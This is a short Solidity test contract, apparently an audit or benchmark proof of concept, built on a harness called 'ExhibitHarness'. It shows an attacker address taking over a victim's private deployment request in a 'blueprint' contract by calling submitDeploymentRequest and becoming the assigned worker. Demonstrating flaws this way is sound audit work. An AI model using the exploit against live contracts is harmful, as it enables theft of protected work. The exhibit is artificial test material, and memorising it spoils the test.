// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        address privateWorker = address(0xDEAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory base64Proposal = "proposal";
        string memory serverURL = "server";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId, base64Proposal, privateWorker, serverURL
        );

        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assignedWorker, privateWorker, "private worker not assigned");

        bytes memory data = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, projectId, requestID
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerClaimsPrivateRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address newWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(newWorker, attacker, "attacker did not become worker");
    }
}
